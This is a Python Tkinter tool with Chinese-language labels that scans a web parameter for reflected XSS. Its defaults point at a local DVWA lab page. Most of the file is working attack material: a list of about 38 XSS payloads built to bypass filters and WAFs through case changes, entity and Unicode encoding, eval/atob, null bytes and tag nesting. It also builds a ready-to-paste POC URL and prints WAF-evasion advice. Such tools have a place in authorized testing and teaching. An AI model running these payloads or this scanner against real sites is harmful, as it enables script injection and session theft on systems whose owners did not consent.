import tkinter as tk
from tkinter import ttk, scrolledtext
import requests
import threading
import re
import html as htmllib


DEFAULT_URL = "http://127.0.0.1/vulnerabilities/xss_r/"
DEFAULT_COOKIE = "PHPSESSID=dfdcidmcum1pnlbrm3g36t5am4; security=low"

PROBE = "XSSTEST_9981"

# 每条: (payload, 描述, 绕过类型)
PAYLOADS = [
    # ── 基础直接注入 ──────────────────────────────────────────────
    ('<script>alert(1)</script>',                          '基础 script 标签',              '无绕过'),
    ('<SCRIPT>alert(1)</SCRIPT>',                          '大写 SCRIPT',                   '大小写'),
    ('<Script>alert(1)</Script>',                          '混合大小写',                    '大小写'),
    ('<scr<script>ipt>alert(1)</scr</script>ipt>',         '嵌套 script 绕过过滤',          '标签嵌套'),
    ('<script >alert(1)</script>',                         'script 后加空格',               '空白字符'),
    ('<script\t>alert(1)</script>',                        'script 后加 Tab',               '空白字符'),
    ('<script\n>alert(1)</script>',                        'script 后加换行',               '空白字符'),

    # ── 事件属性注入 ──────────────────────────────────────────────
    ('<img src=x onerror=alert(1)>',                       'img onerror',                   '事件属性'),
    ('<img src=x onerror="alert(1)">',                     'img onerror 双引号',            '事件属性'),
    ('<img src=x onerror=\'alert(1)\'>',                   'img onerror 单引号',            '事件属性'),
    ('<svg onload=alert(1)>',                              'svg onload',                    '事件属性'),
    ('<svg/onload=alert(1)>',                              'svg/onload 无空格',             '事件属性'),
    ('<body onload=alert(1)>',                             'body onload',                   '事件属性'),
    ('<input autofocus onfocus=alert(1)>',                 'input onfocus autofocus',       '事件属性'),
    ('<select autofocus onfocus=alert(1)>',                'select onfocus',                '事件属性'),
    ('<video src=x onerror=alert(1)>',                     'video onerror',                 '事件属性'),
    ('<details open ontoggle=alert(1)>',                   'details ontoggle',              '事件属性'),
    ('<marquee onstart=alert(1)>',                         'marquee onstart',               '事件属性'),

    # ── javascript: 协议 ─────────────────────────────────────────
    ('<a href="javascript:alert(1)">click</a>',            'a href javascript:',            'JS协议'),
    ('<a href=javascript:alert(1)>x</a>',                  'a href 无引号',                 'JS协议'),
    ('<iframe src="javascript:alert(1)">',                 'iframe javascript:',            'JS协议'),

    # ── 编码绕过 ─────────────────────────────────────────────────
    ('<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>',
                                                           'HTML实体编码 alert(1)',         'HTML实体'),
    ('<img src=x onerror=alert(1)>',
                                                           'Unicode 转义 alert',            'Unicode'),
    ('<script>eval(atob("YWxlcnQoMSk="))</script>',        'base64 eval atob',              'Base64'),
    ('<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>',
                                                           'fromCharCode',                  'CharCode'),

    # ── 大小写 + 编码混合 ────────────────────────────────────────
    ('<ImG sRc=x oNeRrOr=alert(1)>',                      '属性大小写混合',                '大小写'),
    ('<SCRIPT>alert(String.fromCharCode(49))</SCRIPT>',    '大写+fromCharCode',             '大小写+CharCode'),

    # ── 过滤 script 关键词绕过 ───────────────────────────────────
    ('<img src=x onerror=alert`1`>',                       '反引号传参 alert`1`',           '反引号'),
    ('<img src=x onerror="alert(1);//">',                  '注释结尾',                      '注释'),
    ('<img src=x onerror=[].constructor.constructor(\'alert(1)\')()>',
                                                           'constructor 链',                '原型链'),

    # ── 截断/闭合上下文 ──────────────────────────────────────────
    ('</pre><script>alert(1)</script><pre>',               '闭合 pre 标签',                 '标签闭合'),
    ('">\' <script>alert(1)</script>',                     '闭合属性+script',               '标签闭合'),
    ('</title><script>alert(1)</script>',                  '闭合 title',                    '标签闭合'),

    # ── WAF 绕过专项 ─────────────────────────────────────────────
    ('<scr\x00ipt>alert(1)</script>',                      '空字节截断',                    'WAF绕过'),
    ('<img src="x" onerror = "alert(1)">',                 '属性等号两侧空格',              'WAF绕过'),
    ('<img/src=x/onerror=alert(1)>',                       '斜线分隔属性',                  'WAF绕过'),
    ('%3Cscript%3Ealert(1)%3C/script%3E',                  'URL 全编码',                    'WAF绕过'),
    ('&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;',     '十六进制实体',                  'WAF绕过'),
]

WAF_SIGNS = ["forbidden", "blocked", "waf", "firewall", "illegal",
             "not allowed", "detected", "violation", "access denied"]


def parse_cookies(s: str) -> dict:
    result = {}
    for part in s.split(";"):
        part = part.strip()
        if "=" in part:
            k, v = part.split("=", 1)
            result[k.strip()] = v.strip()
    return result


def decode_resp(resp) -> str:
    for enc in ("gbk", "utf-8"):
        try:
            return resp.content.decode(enc)
        except Exception:
            pass
    return resp.content.decode("utf-8", errors="replace")


def reflected_in_body(payload: str, body: str) -> bool:
    """检测 payload 是否原样反射（未被实体编码）"""
    # 去掉 HTML 实体编码后比较
    decoded_body = htmllib.unescape(body)
    return payload in decoded_body or payload.lower() in decoded_body.lower()


def is_executable(payload: str, body: str) -> bool:
    """
    判断 payload 是否以可执行形式出现在页面中：
    - <script> 标签出现在 body（未被编码）
    - 事件属性出现在标签内
    - javascript: 协议出现在 href/src
    """
    decoded = htmllib.unescape(body)
    low = decoded.lower()
    pl = payload.lower()

    # 检查关键可执行特征是否出现
    for marker in ["<script", "onerror=", "onload=", "onfocus=", "ontoggle=",
                   "onstart=", "javascript:", "eval(", "alert"]:
        if marker in pl and marker in low:
            # 还要确保这部分没有被 &lt; 实体编码
            if payload in decoded:
                return True
    return False


class XssTool:
    def __init__(self, root):
        self.root = root
        self.root.title("反射型 XSS 检测工具")
        self.root.geometry("860x760")
        self.root.resizable(False, False)

        self.session = None
        self.success_payloads = []
        self.waf_detected = False
        self._build_ui()

    def _build_ui(self):
        pad = {"padx": 10, "pady": 5}

        cfg = ttk.LabelFrame(self.root, text="目标配置")
        cfg.pack(fill="x", **pad)

        ttk.Label(cfg, text="目标 URL:").grid(row=0, column=0, sticky="w", padx=6, pady=4)
        self.url_var = tk.StringVar(value=DEFAULT_URL)
        ttk.Entry(cfg, textvariable=self.url_var, width=80).grid(row=0, column=1, padx=6, pady=4)

        ttk.Label(cfg, text="Cookie:  ").grid(row=1, column=0, sticky="w", padx=6, pady=4)
        self.cookie_var = tk.StringVar(value=DEFAULT_COOKIE)
        ttk.Entry(cfg, textvariable=self.cookie_var, width=80).grid(row=1, column=1, padx=6, pady=4)

        ttk.Label(cfg, text="参数名:  ").grid(row=2, column=0, sticky="w", padx=6, pady=4)
        self.param_var = tk.StringVar(value="name")
        ttk.Entry(cfg, textvariable=self.param_var, width=20).grid(row=2, column=1, sticky="w", padx=6, pady=4)

        ttk.Label(cfg, text="请求方式:").grid(row=3, column=0, sticky="w", padx=6, pady=4)
        self.method_var = tk.StringVar(value="GET")
        method_cb = ttk.Combobox(cfg, textvariable=self.method_var, values=["GET", "POST"], width=8, state="readonly")
        method_cb.grid(row=3, column=1, sticky="w", padx=6, pady=4)

        btn_frame = ttk.Frame(self.root)
        btn_frame.pack(fill="x", padx=10, pady=4)
        self.detect_btn = ttk.Button(btn_frame, text="开始检测", command=self._start)
        self.detect_btn.pack(side="left", padx=4)
        ttk.Button(btn_frame, text="清空日志", command=self._clear_log).pack(side="left", padx=4)
        self.status_var = tk.StringVar(value="就绪")
        ttk.Label(btn_frame, textvariable=self.status_var, foreground="gray").pack(side="left", padx=10)

        self.progress = ttk.Progressbar(self.root, mode="determinate", maximum=len(PAYLOADS))
        self.progress.pack(fill="x", padx=10, pady=2)

        log_frame = ttk.LabelFrame(self.root, text="检测日志")
        log_frame.pack(fill="both", expand=True, **pad)
        self.log = scrolledtext.ScrolledText(log_frame, state="disabled", height=22, font=("Consolas", 9))
        self.log.pack(fill="both", expand=True, padx=4, pady=4)
        self.log.tag_config("success", foreground="green")
        self.log.tag_config("fail",    foreground="gray")
        self.log.tag_config("waf",     foreground="orange")
        self.log.tag_config("error",   foreground="red")
        self.log.tag_config("info",    foreground="blue")
        self.log.tag_config("poc",     foreground="purple")
        self.log.tag_config("header",  font=("Consolas", 10, "bold"))
        self.log.tag_config("bypass",  foreground="#b8860b")

        # POC 展示区
        self.poc_frame = ttk.LabelFrame(self.root, text="最终 POC（可直接在浏览器访问）")
        self.poc_frame.pack(fill="x", padx=10, pady=5)
        self.poc_text = tk.Text(self.poc_frame, height=3, font=("Consolas", 9), state="disabled", wrap="none")
        self.poc_text.pack(fill="x", padx=4, pady=4)
        ttk.Button(self.poc_frame, text="复制 POC", command=self._copy_poc).pack(anchor="e", padx=4, pady=2)

    # ---------------------------------------------------------------- helpers

    def _log(self, msg, tag=""):
        self.log.config(state="normal")
        self.log.insert("end", msg + "\n", tag)
        self.log.see("end")
        self.log.config(state="disabled")

    def _clear_log(self):
        self.log.config(state="normal")
        self.log.delete("1.0", "end")
        self.log.config(state="disabled")

    def _set_poc(self, text):
        self.poc_text.config(state="normal")
        self.poc_text.delete("1.0", "end")
        self.poc_text.insert("end", text)
        self.poc_text.config(state="disabled")

    def _copy_poc(self):
        poc = self.poc_text.get("1.0", "end").strip()
        if poc:
            self.root.clipboard_clear()
            self.root.clipboard_append(poc)

    def _send(self, url, method, param, payload):
        if method == "GET":
            return self.session.get(url, params={param: payload}, timeout=10)
        else:
            return self.session.post(url, data={param: payload}, timeout=10)

    # ---------------------------------------------------------------- detect

    def _start(self):
        self.detect_btn.config(state="disabled")
        self.success_payloads.clear()
        self.waf_detected = False
        self.progress["value"] = 0
        self._set_poc("")

        self.session = requests.Session()
        self.session.cookies.update(parse_cookies(self.cookie_var.get()))
        self.session.headers.update({"User-Agent": "Mozilla/5.0",
                                      "Referer": self.url_var.get()})
        threading.Thread(target=self._detect_thread, daemon=True).start()

    def _detect_thread(self):
        url = self.url_var.get().strip()
        param = self.param_var.get().strip()
        method = self.method_var.get()

        self.root.after(0, lambda: self.status_var.set("检测中..."))
        self.root.after(0, lambda: self._log("=" * 64, "header"))
        self.root.after(0, lambda: self._log(f"[*] 目标  : {url}", "info"))
        self.root.after(0, lambda: self._log(f"[*] 参数  : {param}  方法: {method}", "info"))
        self.root.after(0, lambda: self._log(f"[*] 向量数: {len(PAYLOADS)}", "info"))
        self.root.after(0, lambda: self._log("=" * 64, "header"))

        # 第一步：探针确认反射点
        try:
            r = self._send(url, method, param, PROBE)
            body = decode_resp(r)
            if PROBE in body:
                self.root.after(0, lambda: self._log(f"[*] 反射点确认：参数 '{param}' 内容被原样反射到页面", "info"))
            else:
                self.root.after(0, lambda: self._log(f"[!] 未检测到反射点，结果可能不准确", "waf"))
        except Exception as e:
            self.root.after(0, lambda: self._log(f"[!] 探针请求失败: {e}", "error"))

        waf_list = []
        bypass_groups = {}   # bypass_type -> [(payload, desc)]

        for i, (payload, desc, bypass_type) in enumerate(PAYLOADS):
            try:
                resp = self._send(url, method, param, payload)
                body = decode_resp(resp)
                status = resp.status_code
                body_low = body.lower()

                # WAF 判断
                is_waf = status in (403, 406, 418, 429, 503) or \
                         any(w in body_low for w in WAF_SIGNS)
                if is_waf:
                    self.waf_detected = True
                    waf_list.append((payload, desc, bypass_type, status))
                    msg = f"[WAF] {desc}  HTTP {status}"
                    self.root.after(0, lambda m=msg: self._log(m, "waf"))
                    self.root.after(0, lambda v=i+1: self.progress.configure(value=v))
                    continue

                # 反射检测
                reflected = reflected_in_body(payload, body)
                executable = is_executable(payload, body)

                if executable:
                    self.success_payloads.append((payload, desc, bypass_type))
                    bypass_groups.setdefault(bypass_type, []).append((payload, desc))
                    msg = f"[+] 可执行反射  [{bypass_type}] {desc}"
                    self.root.after(0, lambda m=msg: self._log(m, "success"))
                elif reflected:
                    msg = f"[~] 反射但被编码 [{bypass_type}] {desc}"
                    self.root.after(0, lambda m=msg: self._log(m, "bypass"))
                else:
                    msg = f"[-] 未反射       {desc}"
                    self.root.after(0, lambda m=msg: self._log(m, "fail"))

            except requests.exceptions.Timeout:
                msg = f"[T] 超时跳过  {desc}"
                self.root.after(0, lambda m=msg: self._log(m, "fail"))
            except Exception as e:
                msg = f"[!] 异常  {desc}  {e}"
                self.root.after(0, lambda m=msg: self._log(m, "error"))

            self.root.after(0, lambda v=i+1: self.progress.configure(value=v))

        self.root.after(0, lambda: self._finish(url, param, method, waf_list, bypass_groups))

    def _finish(self, url, param, method, waf_list, bypass_groups):
        self._log("=" * 64, "header")

        # WAF 分析
        if self.waf_detected:
            self._log(f"\n[!] 检测到 WAF，共拦截 {len(waf_list)} 个 payload，分析如下：", "waf")
            blocked_types = set(t for _, _, t, _ in waf_list)
            self._log(f"    被拦截的绕过类型: {', '.join(blocked_types)}", "waf")
            passed_types = set(t for _, _, t in self.success_payloads)
            if passed_types:
                self._log(f"    成功绕过的类型:   {', '.join(passed_types)}", "success")
            self._log("\n    WAF 绕过建议：", "waf")
            self._log("    1. 大小写混淆：<ScRiPt>alert(1)</ScRiPt>", "waf")
            self._log("    2. 属性双重编码：onerror=&#97;lert(1)", "waf")
            self._log("    3. 空白字符替换：<img/src=x/onerror=alert(1)>", "waf")
            self._log("    4. 事件属性替代：ontoggle / onfocus / onstart", "waf")
            self._log("    5. JS 编码：eval(atob(...)) / fromCharCode", "waf")
            self._log("    6. 标签嵌套：<scr<script>ipt>alert(1)</script>", "waf")

        # 结果汇总
        if self.success_payloads:
            best_payload, best_desc, best_type = self.success_payloads[0]

            self._log(f"\n[+] 目标存在反射型 XSS，共 {len(self.success_payloads)} 个可执行 payload", "success")
            self._log(f"\n    各绕过类型分布：", "info")
            for btype, items in bypass_groups.items():
                self._log(f"    [{btype}] {len(items)} 个", "info")

            # 构造 POC URL
            import urllib.parse
            if method == "GET":
                poc_url = f"{url}?{param}={urllib.parse.quote(best_payload)}"
            else:
                poc_url = f"POST {url}  data: {param}={urllib.parse.quote(best_payload)}"

            self._log(f"\n[POC] 最优 payload: {best_desc}", "poc")
            self._log(f"  payload : {best_payload}", "poc")
            self._log(f"  POC URL : {poc_url}", "poc")
            self._log(f"\n  所有可用 payload：", "poc")
            for pl, desc, btype in self.success_payloads:
                self._log(f"    [{btype}] {pl}", "poc")

            self._set_poc(poc_url)
            self.status_var.set(f"存在 XSS — {len(self.success_payloads)} 个 payload 可执行 alert(1)")
        else:
            self._log("[*] 未发现可执行的反射型 XSS", "info")
            if self.waf_detected:
                self._log("[*] 目标存在 WAF，建议手动尝试上述绕过方案", "waf")
            self.status_var.set("检测完成 — 未发现漏洞")

        self._log("=" * 64, "header")
        self.detect_btn.config(state="normal")


if __name__ == "__main__":
    root = tk.Tk()
    XssTool(root)
    root.mainloop()
